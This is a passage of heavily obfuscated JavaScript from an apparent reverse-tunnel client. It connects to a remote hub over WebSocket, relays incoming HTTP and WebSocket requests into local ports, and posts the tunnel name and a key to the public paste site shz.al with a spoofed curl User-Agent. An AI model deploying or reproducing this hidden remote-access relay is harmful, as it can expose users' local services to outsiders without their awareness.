                'AZMuc': mD(0x7aa),
                'kMvzG': function (d, f) {
                    return d !== f;
                },
                'PeWeG': mD(0xd8f),
                'GszaI': mD(0xe27),
                'PraLZ': mD(0x10bd),
                'WLzGS': function (d, f) {
                    return d !== f;
                },
                'sXwVR': 'ack',
                'udZry': function (d, f, g) {
                    return d(f, g);
                },
                'uBdtn': 'alive',
                'rJaHv': mD(0xdfc),
                'vKInd': mD(0x8c7),
                'NfjFq': 'ws_open',
                'xOYxI': mD(0xc31),
                'ADjWb': 'open',
                'odhTP': 'close',
                'xiyDS': mD(0x384)
            }, b = a['YHjWo'](a0aA, this['hubUrl']);
        if (b)
            throw new Error(b);
        const c = a['YHjWo'](a0ay, this['hubUrl']) ? await a[mD(0x4d1)](a0aD, this['hubUrl'], this[mD(0x149)]) : this[mD(0xb52)];
        return this[mD(0xee)] = c, this[mD(0xf53)] = ''[mD(0x10da)](this[mD(0x7d5)] || c, '/')[mD(0x10da)](this['kname']), new Promise((d, f) => {
            const mF = mD, g = {
                    'SgfqA': function (q, r) {
                        return q(r);
                    },
                    'OfdkM': function (q) {
                        const mE = a0b;
                        return a[mE(0xa68)](q);
                    },
                    'QFCJM': a[mF(0x4ec)],
                    'CVjMn': function (q, r) {
                        const mG = mF;
                        return a[mG(0xc3f)](q, r);
                    },
                    'iGAVm': a[mF(0xba2)],
                    'UUIlj': a[mF(0xa25)],
                    'YOqrg': a[mF(0xea4)],
                    'iqbgS': function (q, r) {
                        const mH = mF;
                        return a[mH(0x5fc)](q, r);
                    },
                    'RfFjT': a[mF(0x974)],
                    'mxpDC': function (q) {
                        const mI = mF;
                        return a[mI(0xa68)](q);
                    },
                    'zItCX': function (q, r, s) {
                        const mJ = mF;
                        return a[mJ(0x4d1)](q, r, s);
                    },
                    'nOWyW': a['uBdtn'],
                    'eqfAe': a['rJaHv'],
                    'EhNMX': a['vKInd'],
                    'HaQgC': a[mF(0xcdc)],
                    'BQvGp': a['xOYxI'],
                    'lTLYY': mF(0x32d)
                }, h = a0ad(c);
            let i;
            try {
                i = this[mF(0x10ca)] ? this['_wsFactory'](h) : new a0cS(h);
            } catch (q) {
                return f(q);
            }
            this['_hubWs'] = i;
            const j = new Map();
            let k = ![], l = ![], m = null;
            const n = () => {
                    const mK = mF;
                    m && (g['SgfqA'](clearInterval, m), m = null);
                    for (const r of j[mK(0x57b)]())
                        r['stop']();
                    j[mK(0xc36)]();
                }, o = () => {
                    const mL = mF;
                    !k && (k = !![], n(), a[mL(0x5e2)](d));
                }, p = r => {
                    const mM = mF;
                    !k && (k = !![], g['OfdkM'](n), g[mM(0xb7c)](f, r));
                };
            i['on'](a[mF(0x7c2)], () => {
                const mN = mF, r = {
                        't': g[mN(0x8fd)],
                        'v': 0x1,
                        'kname': this['kname'],
                        'version': a0aH[mN(0x78a)],
                        'ports': [...this[mN(0xbdf)]][mN(0xc7d)]((s, t) => s - t)
                    };
                r['public_url'] = this['publicUrl'] || c, this[mN(0xde3)] && (r['group'] = this['group']), this['_send'](r);
            }), i['on'](mF(0x163), (r, s) => {
                const mO = mF;
                if (s)
                    return;
                let t;
                try {
                    t = JSON[mO(0x29e)](r[mO(0x1165)](g['UUIlj']));
                } catch (u) {
                    return;
                }
                if (!l) {
                    const v = mO(0x859)[mO(0x136)]('|');
                    let w = 0x0;
                    while (!![]) {
                        switch (v[w++]) {
                        case '0':
                            if (!t['ok']) {
                                g['SgfqA'](p, new a0aG(t['code'] || g[mO(0x96c)], t['message'] || ''));
                                return;
                            }
                            continue;
                        case '1':
                            return;
                        case '2':
                            if (g[mO(0x4ad)](t['t'], g[mO(0xad4)]))
                                return;
                            continue;
                        case '3':
                            this[mO(0x1125)] = g[mO(0x4e0)](a0aF);
                            continue;
                        case '4':
                            m = g['zItCX'](setInterval, () => {
                                const mP = mO;
                                if (this[mP(0x83e)] || g[mP(0xbb0)](i['readyState'], a0cS[mP(0x888)]))
                                    return;
                                this[mP(0x3cf)]({ 't': g[mP(0x4f9)] });
                            }, this[mO(0x6ab)]);
                            continue;
                        case '5':
                            this[mO(0xe84)] = g[mO(0x87b)];
                            continue;
                        case '6':
                            this[mO(0x340)][mO(0xc59)]('[KMODE3]\x20✅\x20已连接\x20hub\x20'[mO(0x10da)](c, mO(0x2b1))[mO(0x10da)](this[mO(0x9c2)], ',\x20中继地址\x20')[mO(0x10da)](this[mO(0xf53)], ')'));
                            continue;
                        case '7':
                            this[mO(0x1a0)] = 0x0;
                            continue;
                        case '8':
                            l = !![];
                            continue;
                        case '9':
                            this[mO(0x9ce)] = null;
                            continue;
                        }
                        break;
                    }
                }
                switch (t['t']) {
                case g['eqfAe']:
                    break;
                case g[mO(0xe1f)]:
                    this[mO(0x6b7)](t)[mO(0x3e6)](() => {
                    });
                    break;
                case g[mO(0xf09)]: {
                        const x = new a0cU(this, i, t['id'], t);
                        j[mO(0xaca)](t['id'], x), x[mO(0xed8)]();
                        break;
                    }
                case g[mO(0x295)]: {
                        const y = j[mO(0x951)](t['id']);
                        if (y)
                            y['fromHub'](t);
                        break;
                    }
                case g[mO(0x73d)]: {
                        const z = j[mO(0x951)](t['id']);
                        z && (j[mO(0x7b1)](t['id']), z['closeFromHub'](t));
                        break;
                    }
                default:
                    break;
                }
            }), i['on'](a[mF(0x4c7)], () => {
                const mQ = mF;
                this[mQ(0xe9)] = null;
                if (l)
                    a[mQ(0x5e2)](o);
                else
                    a[mQ(0xed4)](p, new Error(mQ(0x11ad)));
            }), i['on'](a[mF(0x10dd)], r => {
                if (!l)
                    a['YHjWo'](p, r);
            });
        });
    }
    async [a0dc(0x6b7)](a) {
        const mR = a0dc, b = {
                'zLNHc': function (k, l) {
                    return k(l);
                },
                'BKgPW': mR(0x9ae),
                'cPrzH': function (k, l) {
                    return k === l;
                },
                'EMDzh': mR(0xcec),
                'uRHEE': function (k, l, m) {
                    return k(l, m);
                },
                'UVEqq': function (k, l) {
                    return k(l);
                },
                'shIvx': mR(0x666),
                'VwNIF': mR(0xc23),
                'hCOBO': mR(0x7ce),
                'FEenT': mR(0x1c0)
            }, c = a['id'], d = a[mR(0x415)] || mR(0xe96), g = b['zLNHc'](String, a[mR(0xbf0)] || b[mR(0x10e0)])['toUpperCase'](), h = a[mR(0xd60)] || '/', i = a[mR(0xf80)] || '', j = a['body_b64'] ? Buffer[mR(0x877)](a['body_b64'], mR(0xc23)) : Buffer[mR(0xd72)](0x0);
        this['relayCount'] += 0x1;
        try {
            let k, l;
            b['cPrzH'](d, b[mR(0xa1c)]) ? (k = b[mR(0xd80)](parseInt, a[mR(0xcec)], 0xa) || 0x0, l = b[mR(0x715)](a0am, a0ag)) : (k = this[mR(0xcec)], l = null);
            const {
                status: m,
                headers: n,
                body: o
            } = await b[mR(0x7d9)](a0aw, {
                'port': k,
                'whitelist': l,
                'method': g,
                'path': h,
                'query': i,
                'headers': a[mR(0x8d)],
                'body': j,
                'maxBody': this[mR(0x983)],
                'relayTimeout': this[mR(0xb81)],
                'requestFn': this[mR(0x149)] || undefined
            });
            this[mR(0x3cf)]({
                't': b[mR(0x10f9)],
                'id': c,
                'status': m,
                'headers': n,
                'body_b64': o[mR(0x1165)](b[mR(0x71e)])
            });
        } catch (p) {
            const q = p && p[mR(0x775)] ? p[mR(0x775)] : p && b[mR(0x16e)](p[mR(0x975)], b[mR(0xd8)]) ? b['hCOBO'] : b[mR(0x58e)];
            this[mR(0xe21)](c, q, String(p && p[mR(0x163)] || p)[mR(0xb3a)](0x0, 0x12c));
        }
    }
    [a0dc(0x10d5)](a, b, c, d, f) {
        return a0as(a, b, c, d, f, this['_maxBody']);
    }
    [a0dc(0xe21)](a, b, c) {
        const mS = a0dc, d = { 'bAyBM': mS(0xecf) };
        this[mS(0x3cf)]({
            't': d['bAyBM'],
            'id': a,
            'code': b,
            'message': c
        });
    }
}
class a0cU {
    constructor(a, b, c, d) {
        const mT = a0dc, g = {
                'wrrqZ': mT(0xa90),
                'pgHAA': function (i, j, l) {
                    return i(j, l);
                },
                'OHvEP': function (i, j) {
                    return i(j);
                },
                'PuLAK': 'sec-websocket-'
            };
        this[mT(0x419)] = a, this[mT(0xd2)] = b, this[mT(0x689)] = c, this[mT(0xd60)] = d[mT(0xd60)] || g[mT(0x1140)], this[mT(0xf80)] = d[mT(0xf80)] || '', this['port'] = g[mT(0xcd8)](parseInt, d['port'], 0xa) || 0x0;
        const h = {};
        for (const [i, j] of Object[mT(0x82e)](g[mT(0x952)](a0ae, d[mT(0x8d)]))) {
            if (!i[mT(0x9f4)]()[mT(0x1071)](g[mT(0xd67)]))
                h[i] = j;
        }
        this[mT(0x8d)] = h, this[mT(0x7f3)] = null, this['stopped'] = ![], this[mT(0x2c9)] = [];
    }
    [a0dc(0xed8)]() {
        const mU = a0dc, a = {
                'sbTjm': mU(0xc31),
                'haMxq': mU(0xc2a),
                'tPXnw': mU(0xc23),
                'GozIt': mU(0x669),
                'ONjqE': function (g, h) {
                    return g(h);
                },
                'NqPzi': mU(0x32d),
                'HIBJe': function (g, h) {
                    return g + h;
                },
                'raxDP': mU(0x9e9),
                'oaIbq': 'message',
                'AbBRv': mU(0x23b)
            };
        if (this[mU(0xcec)] && !a0am(a0ag)[mU(0xc15)](this[mU(0xcec)])) {
            this[mU(0x68a)] = !![], this[mU(0x419)][mU(0x3cf)]({
                't': mU(0x669),
                'id': this[mU(0x689)],
                'ok': ![],
                'message': mU(0xdb8)[mU(0x10da)](this[mU(0xcec)], mU(0x772))
            });
            return;
        }
        const b = this['port'] || this[mU(0x419)][mU(0xcec)], c = mU(0xdb6)[mU(0x10da)](b)[mU(0x10da)](this[mU(0xd60)])[mU(0x10da)](this[mU(0xf80)] ? a[mU(0xa2a)]('?', this['query']) : '');
        let d;
        try {
            d = this['mgr'][mU(0x10ca)] ? this['mgr'][mU(0x10ca)](c) : new a0cS(c, { 'headers': this[mU(0x8d)] });
        } catch (g) {
            this[mU(0x68a)] = !![], this[mU(0x419)][mU(0x3cf)]({
                't': a[mU(0xa7a)],
                'id': this[mU(0x689)],
                'ok': ![],
                'message': a[mU(0x1131)](String, g[mU(0x163)] || g)['slice'](0x0, 0xc8)
            });
            return;
        }
        this['localWs'] = d;
        let f = ![];
        d['on'](a[mU(0x14e)], () => {
            const mV = mU;
            f = !![], this[mV(0x419)][mV(0x3cf)]({
                't': mV(0x669),
                'id': this[mV(0x689)],
                'ok': !![]
            }), this['_flushPendingFromHub']();
        }), d['on'](a['oaIbq'], (h, i) => {
            const mW = mU;
            this[mW(0x419)][mW(0x3cf)]({
                't': a[mW(0xaa3)],
                'id': this[mW(0x689)],
                'bt': i ? a[mW(0x355)] : mW(0x746),
                'data_b64': Buffer[mW(0x877)](h)[mW(0x1165)](a['tPXnw'])
            });
        }), d['on'](mU(0x384), h => {
            const mX = mU;
            !f && !this[mX(0x68a)] && (this[mX(0x68a)] = !![], this[mX(0x419)][mX(0x3cf)]({
                't': a['GozIt'],
                'id': this[mX(0x689)],
                'ok': ![],
                'message': a[mX(0x1131)](String, h[mX(0x163)] || h)['slice'](0x0, 0xc8)
            }));
        }), d['on'](a[mU(0xe0b)], (h, i) => {
            const mY = mU;
            if (this['stopped'])
                return;
            this['stopped'] = !![], this[mY(0x419)][mY(0x3cf)]({
                't': a[mY(0xf14)],
                'id': this[mY(0x689)],
                'ws_code': h || 0x3e8,
                'reason': i ? i[mY(0x1165)]() : mY(0xba1)
            });
        });
    }
    [a0dc(0x981)](a) {
        const mZ = a0dc, b = {
                'CLlvm': function (c, d) {
                    return c !== d;
                },
                'CIlyL': function (c, d) {
                    return c === d;
                }
            };
        if (this['stopped'])
            return;
        if (!this[mZ(0x7f3)] || b['CLlvm'](this['localWs'][mZ(0x119f)], a0cS[mZ(0x888)])) {
            this[mZ(0x7f3)] && b[mZ(0x9d2)](this[mZ(0x7f3)]['readyState'], a0cS[mZ(0xd5)]) && this[mZ(0x2c9)]['push'](a);
            return;
        }
        this[mZ(0x191)](), this[mZ(0x9b2)](a);
    }
    [a0dc(0x191)]() {
        const n0 = a0dc, a = {
                'UDRXI': function (b, c) {
                    return b === c;
                }
            };
        while (this[n0(0x2c9)]['length'] && this[n0(0x7f3)] && a[n0(0x1084)](this[n0(0x7f3)][n0(0x119f)], a0cS[n0(0x888)])) {
            this['_sendToLocal'](this['_pendingFromHub'][n0(0x78d)]());
        }
    }
    [a0dc(0x9b2)](a) {
        const n1 = a0dc, b = {
                'SuAPu': n1(0xc23),
                'wtiuS': function (d, g) {
                    return d === g;
                },
                'IbIrB': n1(0xc2a),
                'AmNis': n1(0xe27)
            }, c = Buffer[n1(0x877)](a[n1(0x9b9)] || '', b[n1(0x721)]);
        if (b[n1(0xef6)](a['bt'], b[n1(0x111c)]))
            this[n1(0x7f3)]['send'](c, { 'binary': !![] });
        else
            this['localWs'][n1(0x6a5)](c[n1(0x1165)](b[n1(0x46e)]), { 'binary': ![] });
    }
    [a0dc(0x1169)](a) {
        const n2 = a0dc;
        this[n2(0x68a)] = !![];
        if (this['localWs'] && this[n2(0x7f3)][n2(0x119f)] === a0cS[n2(0x888)])
            try {
                this['localWs']['close'](0x3e8, Buffer[n2(0x877)](String(a[n2(0x593)] || '')));
            } catch (b) {
            }
    }
    ['stop']() {
        const n3 = a0dc, a = {
                'enqmI': function (b, c) {
                    return b !== c;
                }
            };
        this['stopped'] = !![];
        if (this[n3(0x7f3)] && a[n3(0x97a)](this['localWs'][n3(0x119f)], a0cS[n3(0x933)]))
            try {
                this[n3(0x7f3)][n3(0x23b)](0x3e9);
            } catch (b) {
            }
    }
}
class a0cV {
    constructor(a) {
        const n4 = a0dc;
        this[n4(0x366)] = new Map(), this[n4(0x340)] = a || a0S, this[n4(0xf79)] = null;
    }
    async [a0dc(0x7aa)](a, b, c, d = 'dynamic', f = 0x3a98, g = '') {
        const n5 = a0dc, h = {
                'KgQRr': function (p, q) {
                    return p(q);
                },
                'cShXw': n5(0x113a),
                'SbwOB': n5(0x648),
                'kwwvc': n5(0x40f),
                'JXjAK': function (p, q) {
                    return p || q;
                },
                'lSIPp': function (p, q) {
                    return p instanceof q;
                },
                'nFANi': n5(0xc60),
                'BOpjv': n5(0xebe),
                'IFmKc': n5(0x760),
                'dYdwH': n5(0xf6b)
            }, i = h[n5(0x402)](a0a8, b), j = a0az(a);
        if (i)
            return {
                'snapshot': {
                    'kname': (b || '')['trim']()[n5(0x9f4)](),
                    'hub': j,
                    'source': d,
                    'tunnel_status': 'failed',
                    'ports': [...c || []][n5(0xc7d)]((p, q) => p - q)
                },
                'code': h[n5(0x428)],
                'message': i
            };
        const k = b['trim']()[n5(0x9f4)]();
        if (this['items'][n5(0x3db)](k))
            return {
                'snapshot': this['items'][n5(0x951)](k)[n5(0x647)](),
                'code': h[n5(0xcc2)],
                'message': h[n5(0xba6)]
            };
        const l = this[n5(0xf79)] ? this[n5(0xf79)](j, b, a0aH[n5(0x1163)], c, this['log'], d, (g || '')[n5(0xa4d)]()[n5(0x9f4)]()) : new a0cT(j, b, a0aH[n5(0x1163)], c, this[n5(0x340)], d, h[n5(0x5df)](g, '')[n5(0xa4d)]()[n5(0x9f4)]());
        l[n5(0xed8)]();
        const {
            ok: m,
            err: n
        } = await l['waitConnected'](f);
        if (m)
            return this[n5(0x366)][n5(0xaca)](k, l), {
                'snapshot': l[n5(0x647)](),
                'code': null,
                'message': null
            };
        if (h['lSIPp'](n, a0aG)) {
            l[n5(0xc46)]();
            const p = l[n5(0x647)]();
            return p[n5(0x7b4)] = h['nFANi'], {
                'snapshot': p,
                'code': n[n5(0x975)],
                'message': n[n5(0x163)]
            };
        }
        const o = l[n5(0x647)]();
        return o[n5(0x7b4)] = h['BOpjv'], this['items'][n5(0xaca)](k, l), {
            'snapshot': o,
            'code': h[n5(0x8ee)],
            'message': String(n && n['message'] || h[n5(0x6db)])
        };
    }
    [a0dc(0x4e9)](a) {
        const n6 = a0dc, b = {
                'UsHHF': function (g, h) {
                    return g || h;
                }
            }, c = b[n6(0x414)](a, '')[n6(0xa4d)]()[n6(0x9f4)](), d = this[n6(0x366)]['get'](c);
        if (!d)
            return null;
        const f = d[n6(0x647)]();
        return this[n6(0x366)][n6(0x7b1)](c), d['stop'](), f;
    }
    [a0dc(0x951)](a) {
        const b = {
            'CovoB': function (c, d) {
                return c || d;
            }
        };
        return this['items']['get'](b['CovoB'](a, '')['trim']()['toLowerCase']()) || null;
    }
    ['list']() {
        const n7 = a0dc;
        return [...this[n7(0x366)]['values']()][n7(0xd29)](a => a[n7(0x647)]());
    }
    ['stopAll']() {
        const n8 = a0dc;
        for (const a of this[n8(0x366)]['values']())
            a[n8(0xc46)]();
        this[n8(0x366)][n8(0xc36)]();
    }
}
class a0cW {
    static [a0dc(0x1050)] = ![];
    static [a0dc(0x6b5)] = null;
    static [a0dc(0xd1b)] = /^[A-Za-z0-9+_\-*$=@,;[/\]]+$/;
    static [a0dc(0x33f)] = ![];
    static [a0dc(0x6fc)]() {
        const n9 = a0dc, a = {
                'bNUkA': function (g, h) {
                    return g < h;
                },
                'rmgzH': n9(0xf69),
                'DUmID': function (g, h) {
                    return g < h;
                },
                'EKPuV': n9(0xfd5),
                'gxYFs': function (g, h) {
                    return g === h;
                },
                'OxoIf': function (g, h) {
                    return g + h;
                },
                'RReHD': function (g, h) {
                    return g || h;
                },
                'LSzGZ': n9(0x75e),
                'teqCw': '(未设置,\x20缺省复用\x20KNAME)'
            }, b = a0aH[n9(0xfd5)] || '', c = a0aH[n9(0xbd4)] || a0aH[n9(0xfd5)] || '', d = [];
        if (a[n9(0x474)](b[n9(0x77b)], 0x3))
            d['push']('KNAME\x20过短\x20('[n9(0x10da)](b[n9(0x77b)], n9(0x633)));
        if (!this[n9(0xd1b)][n9(0x367)](b))
            d[n9(0x685)](a[n9(0x6a2)]);
        if (a[n9(0xa94)](c['length'], 0x8))
            d[n9(0x685)](n9(0xcb9)[n9(0x10da)](c[n9(0x77b)], n9(0x34d))[n9(0x10da)](a0aH[n9(0xbd4)] ? 'KNAME_KEY' : a[n9(0x137)], ')'));
        const f = a[n9(0x863)](d[n9(0x77b)], 0x0);
        return !f && !this[n9(0x33f)] && (this[n9(0x33f)] = !![], a0S[n9(0xc59)](a[n9(0xdd9)](n9(0x353)[n9(0x10da)](d['join'](';\x20'), '\x20'), n9(0xf2a)['concat'](a['RReHD'](b, a['LSzGZ']), n9(0x5fe))[n9(0x10da)](a0aH[n9(0xbd4)] ? n9(0xe43)['concat'](a0aH[n9(0xbd4)][n9(0x77b)], ')') : a['teqCw'], ')'))), a0S['info'](n9(0x380))), f;
    }
    static ['reportShzalDebug']() {
        const na = a0dc, a = {
                'lezjB': function (b, c) {
                    return b(c);
                },
                'DdGxQ': na(0x4de)
            };
        return a0aH[na(0xe12)] || a[na(0x45d)](String, process.env.SHZAL_DEBUG || '')[na(0x9f4)]() === a['DdGxQ'];
    }
    static [a0dc(0x5a1)](a, b = null, c = null) {
        const nb = a0dc, d = {
                'ZfStZ': nb(0x9a8),
                'NXkPw': function (i, j) {
                    return i + j;
                },
                'BfPPR': 'curl/8.5.0',
                'xLVVy': nb(0x384),
                'EBTJp': nb(0x199),
                'QiZGt': function (i, j) {
                    return i(j);
                },
                'SmIfo': function (i, j) {
                    return i + j;
                },
                'jPzDl': function (i, j) {
                    return i + j;
                },
                'BvbCR': '\x20请求异常:\x20',
                'jyQSQ': function (i, j) {
                    return i(j);
                },
                'AZvYx': nb(0xf0d),
                'mpLsa': function (i, j) {
                    return i === j;
                },
                'ilwJj': function (i, j, k, l, m) {
                    return i(j, k, l, m);
                },
                'yIQqP': nb(0x249),
                'FUbUJ': function (i, j) {
                    return i + j;
                },
                'ozYfM': '上报失败\x20(状态\x20',
                'PexHt': function (i, j) {
                    return i !== j;
                },
                'PNKPC': function (i, j) {
                    return i !== j;
                },
                'JaMpg': function (i, j) {
                    return i + j;
                },
                'hsngX': nb(0xac6),
                'YEter': nb(0xc41),
                'OCvoL': function (i, j) {
                    return i + j;
                },
                'KeMrp': function (i, j, k, l, m) {
                    return i(j, k, l, m);
                },
                'XZJbG': function (i, j) {
                    return i(j);
                },
                'WEMGf': function (i, j) {
                    return i(j);
                },
                'SSRlS': function (i, j) {
                    return i(j);
                }
            }, f = this[nb(0x838)](), g = i => {
                const nc = nb;
                if (f)
                    a0S[nc(0x16d)](d[nc(0x112b)] + i);
            }, h = d['mpLsa'](b, null);
        return new Promise(i => {
            const ne = nb, j = {
                    'uYnVF': d['EBTJp'],
                    'vYMqX': function (q, r) {
                        return d['QiZGt'](q, r);
                    },
                    'lqvSr': function (q, r) {
                        return d['SmIfo'](q, r);
                    },
                    'oOdqu': function (q, r) {
                        const nd = a0b;
                        return d[nd(0xdd0)](q, r);
                    },
                    'Riirp': d[ne(0x9ed)],
                    'QnCYs': function (q, r) {
                        const nf = ne;
                        return d[nf(0x10f1)](q, r);
                    },
                    'CCmfD': d[ne(0xab2)],
                    'mJmvi': function (q, r) {
                        const ng = ne;
                        return d[ng(0xedb)](q, r);
                    },
                    'qukFl': function (q, r) {
                        return q + r;
                    },
                    'hDVvJ': function (q, r) {
                        const nh = ne;
                        return d[nh(0x485)](q, r);
                    },
                    'qdifv': function (q, r, s, t, u) {
                        const ni = ne;
                        return d[ni(0x427)](q, r, s, t, u);
                    },
                    'CLzbO': function (q, r) {
                        const nj = ne;
                        return d[nj(0x10f1)](q, r);
                    },
                    'LnTPn': d['yIQqP'],
                    'LviKs': function (q, r) {
                        const nk = ne;
                        return d[nk(0x683)](q, r);
                    },
                    'hMJdA': ne(0x539),
                    'mSEfv': function (q, r) {
                        return q(r);
                    },
                    'wmgTi': function (q, r) {
                        return d['FUbUJ'](q, r);
                    },
                    'vIAvY': d['ozYfM']
                }, k = d[ne(0x1dd)](b, null) ? b : a0aH[ne(0xfd5)], l = d[ne(0x738)](c, null) ? c : a0aH[ne(0xbd4)] || a0aH[ne(0xfd5)], m = d[ne(0xeed)](d[ne(0xe5a)], a0k[ne(0x28f)](0xc)[ne(0x1165)](d[ne(0x70d)])), n = [
                    [
                        'c',
                        a
                    ],
                    [
                        'n',
                        k
                    ],
                    [
                        's',
                        l
                    ],
                    [
                        'e',
                        '7d'
                    ]
                ], o = q => {
                    const nl = ne, r = q[nl(0xd29)](([s, t]) => Buffer['from']('--'[nl(0x10da)](m, nl(0x14b))['concat'](s, nl(0x246))[nl(0x10da)](t, '\x0d\x0a')));
                    return r['push'](Buffer['from']('--'[nl(0x10da)](m, '--\x0d\x0a'))), Buffer[nl(0x10da)](r);
                }, p = (q, r, s, t) => {
                    const nm = ne, v = new URL(q), w = a0h[nm(0x5c7)]({
                            'hostname': v[nm(0xe37)],
                            'port': v[nm(0xcec)] || 0x1bb,
                            'path': d[nm(0x485)](v['pathname'], v['search']),
                            'method': s,
                            'headers': {
                                'Content-Type': nm(0x8d5)['concat'](m),
                                'Content-Length': r ? r[nm(0x77b)] : 0x0,
                                'User-Agent': d[nm(0xb98)]
                            }
                        }, x => {
                            const nn = nm;
                            x[nn(0xcc1)](), x['on'](j[nn(0x203)], () => t(x['statusCode']));
                        });
                    w['on'](d[nm(0x517)], x => {
                        const no = nm;
                        j[no(0x100f)](g, j['lqvSr'](j[no(0x49e)](j['oOdqu'](s, '\x20'), q) + j['Riirp'], x[no(0x163)])), j['QnCYs'](t, 0x0);
                    }), w[nm(0x96f)](0x7530, () => w[nm(0x1df)](new Error(nm(0xc1d))));
                    if (r)
                        w[nm(0x438)](r);
                    w[nm(0x199)]();
                };
            d[ne(0x683)](g, d[ne(0x276)](d[ne(0xeed)](ne(0xc67), k) + ne(0xa21) + (l[ne(0x77b)] > 0x0), ')'));
            try {
                d['KeMrp'](p, ne(0x5a6), d[ne(0x650)](o, n), ne(0x1f9), q => {
                    const np = ne;
                    g(np(0xd81) + q);
                    if (q === 0x199) {
                        j[np(0x105e)](g, j['qukFl'](j[np(0x255)](np(0x83b), k), ':*'));
                        const r = n[np(0x111e)](([s]) => s !== 'n');
                        j[np(0x91e)](p, 'https://shz.al/~'[np(0x10da)](k, ':')[np(0x10da)](l), j[np(0x8be)](o, r), j[np(0x1196)], s => {
                            const nq = np;
                            j['QnCYs'](g, j['oOdqu'](j[nq(0x8a)](j[nq(0x225)], s), s === 0xc8 ? nq(0x645) : nq(0xb66))), j[nq(0x100f)](i, j['mJmvi'](s, 0xc8));
                        });
                    } else
                        q === 0xc8 ? (j['LviKs'](g, j[np(0xaa2)]), j[np(0x100f)](i, !![])) : (j['mSEfv'](g, j[np(0x76c)](j[np(0x49e)](j[np(0xd93)], q), ')')), i(![]));
                });
            } catch (q) {
                d[ne(0x907)](g, d[ne(0xdd0)](ne(0x118d), q[ne(0x163)])), d[ne(0x6f3)](i, ![]);
            }
        })[nb(0x4ca)](i => {
            const nr = nb;
            if (i && h)
                this[nr(0x6b5)] = a;
            return i;
        })[nb(0x3e6)](() => ![]);
    }
    static async [a0dc(0x8a7)](a, b = null, c = null) {
        const d = {
            'qbUQn': function (f, g) {
                return f <= g;
            }
        };
        for (let f = 0x1; d['qbUQn'](f, 0x3); f++) {
            if (await this['reportShzal'](a, b, c))
                return;
            f < 0x3 && await new Promise(g => setTimeout(g, 0x3e8 * 0x2 ** f));
        }
    }
    static [a0dc(0xf4c)](a, b) {
        const ns = a0dc, c = {
                'XedtS': function (g, h) {
                    return g + h;
                },
                'XMjgl': ns(0x9a8),
                'GFypD': function (g, h) {
                    return g(h);
                },
                'qsijd': function (g, h) {
                    return g + h;
                },
                'npdPi': 'DELETE',
                'mRVdG': 'curl/8.5.0',
                'QKNoD': 'error'
            }, d = this[ns(0x838)](), f = g => {
                const nt = ns;
                if (d)
                    a0S[nt(0x16d)](c[nt(0x161)](c[nt(0x110b)], g));
            };
        return new Promise(g => {
            const nv = ns, h = {
                    'ePQvZ': function (k, l) {
                        return c['GFypD'](k, l);
                    },
                    'kWsHu': function (k, l) {
                        const nu = a0b;
                        return c[nu(0x161)](k, l);
                    },
                    'iJEHq': nv(0x303)
                }, i = new URL('https://shz.al/~'['concat'](a, ':')[nv(0x10da)](b)), j = a0h[nv(0x5c7)]({
                    'hostname': i['hostname'],
                    'port': i[nv(0xcec)] || 0x1bb,
                    'path': c[nv(0x1052)](i[nv(0x50f)], i[nv(0xbc8)]),
                    'method': c['npdPi'],
                    'headers': { 'User-Agent': c[nv(0x115)] }
                }, k => {
                    const nw = nv;
                    k[nw(0xcc1)](), k['on']('end', () => g(k[nw(0x52a)] === 0xc8));
                });
            j['on'](c[nv(0xe82)], k => {
                const nx = nv;
                h[nx(0x202)](f, h[nx(0xc4e)](h[nx(0x80d)], k['message'])), g(![]);
            }), j['setTimeout'](0x7530, () => j[nv(0x1df)](new Error('shz.al\x20request\x20timeout'))), j[nv(0x199)]();
        });
    }
    static [a0dc(0xe9a)]() {
        const ny = a0dc, a = [
                process.env.USERPROFILE,
                process.env.HOME
            ];
        for (const b of a) {
            if (b && a0l[ny(0xe5d)](b) && a0l[ny(0x208)](b)[ny(0x9fe)]())
                return b;
        }
        try {
            return a0p[ny(0x830)]();
        } catch (c) {
            return process['cwd']();
        }
    }
    static [a0dc(0x301)]() {
        const nz = a0dc, a = {
                'pVoVr': nz(0xd82),
                'qtPRx': '$HOME',
                'nABHD': function (c, d) {
                    return c > d;
                }
            };
        let b = (a0aH[nz(0xd57)] || '')[nz(0xa4d)]();
        if (!b)
            return a0o[nz(0x801)](this[nz(0xe9a)](), a['pVoVr']);
        if (b['startsWith'](a[nz(0x784)]))
            b = a['nABHD'](b['length'], 0x5) ? a0o['join'](this[nz(0xe9a)](), b['slice'](0x5)[nz(0xe3b)](/^[/\\]+/, '')) : this[nz(0xe9a)]();
        else
            b[nz(0x1071)]('~') && (b = a0o[nz(0x7b6)](b[nz(0xe3b)](/^~(?=[/\\]|$)/, this[nz(0xe9a)]())));
        return b;
    }
    static [a0dc(0x1183)](a) {
        const nA = a0dc;
        this['_domain'] = a;
        const b = this[nA(0x301)]();
        try {
            a0l[nA(0x809)](a0o[nA(0xf24)](a0o[nA(0x7b6)](b)), { 'recursive': !![] }), a0l[nA(0x2ad)](b, a), a0S[nA(0xc59)]('[KMODE]\x20📄\x20隧道域名已写入:\x20'[nA(0x10da)](b));
        } catch (c) {
            a0S['warn'](nA(0xe2)[nA(0x10da)](b, '):\x20')[nA(0x10da)](c[nA(0x163)]));
        }
    }
    static ['deleteDomainFile']() {
        const nB = a0dc, a = this[nB(0x301)]();
        try {
            a0l[nB(0xe5d)](a) && a0l[nB(0x208)](a)['isFile']() && (a0l[nB(0x32c)](a), a0S[nB(0xc59)](nB(0xb90)['concat'](a)));
        } catch (b) {
            a0S[nB(0xd20)](nB(0x66d)[nB(0x10da)](a, nB(0x126))['concat'](b[nB(0x163)]));
        }
    }
    static [a0dc(0xf71)]() {
        const nC = a0dc;
        !this[nC(0x1050)] && (this[nC(0x1050)] = !![], this[nC(0x5d4)]());
    }
    static [a0dc(0x2a4)]() {
        const nD = a0dc, a = {
                'KcppT': function (b, c) {
                    return b === c;
                },
                'ZQiKU': nD(0xb4d)
            };
        try {
            const b = a0q[nD(0x1f0)]({
                'input': process['stdin'],
                'terminal': ![]
            });
            b['on'](a[nD(0x41b)], c => {
                const nE = nD;
                a['KcppT'](c[nE(0xa4d)](), nE(0x296)) && console['log'](this[nE(0x6b5)] || nE(0x1c1));
            }), b['on']('close', () => {
            }), b['on']('error', () => {
            });
        } catch (c) {
        }
    }
    static [a0dc(0x452)](a) {
        const nF = a0dc, b = {
                'MeLgN': '[KMODE]\x20⏳\x20隧道域名待定:\x20启动注册未成功,\x20守护循环将按退避重试,\x20成功后自动写入域名文件',
                'DZbPC': function (d, f) {
                    return d === f;
                },
                'GnrcI': function (d, f) {
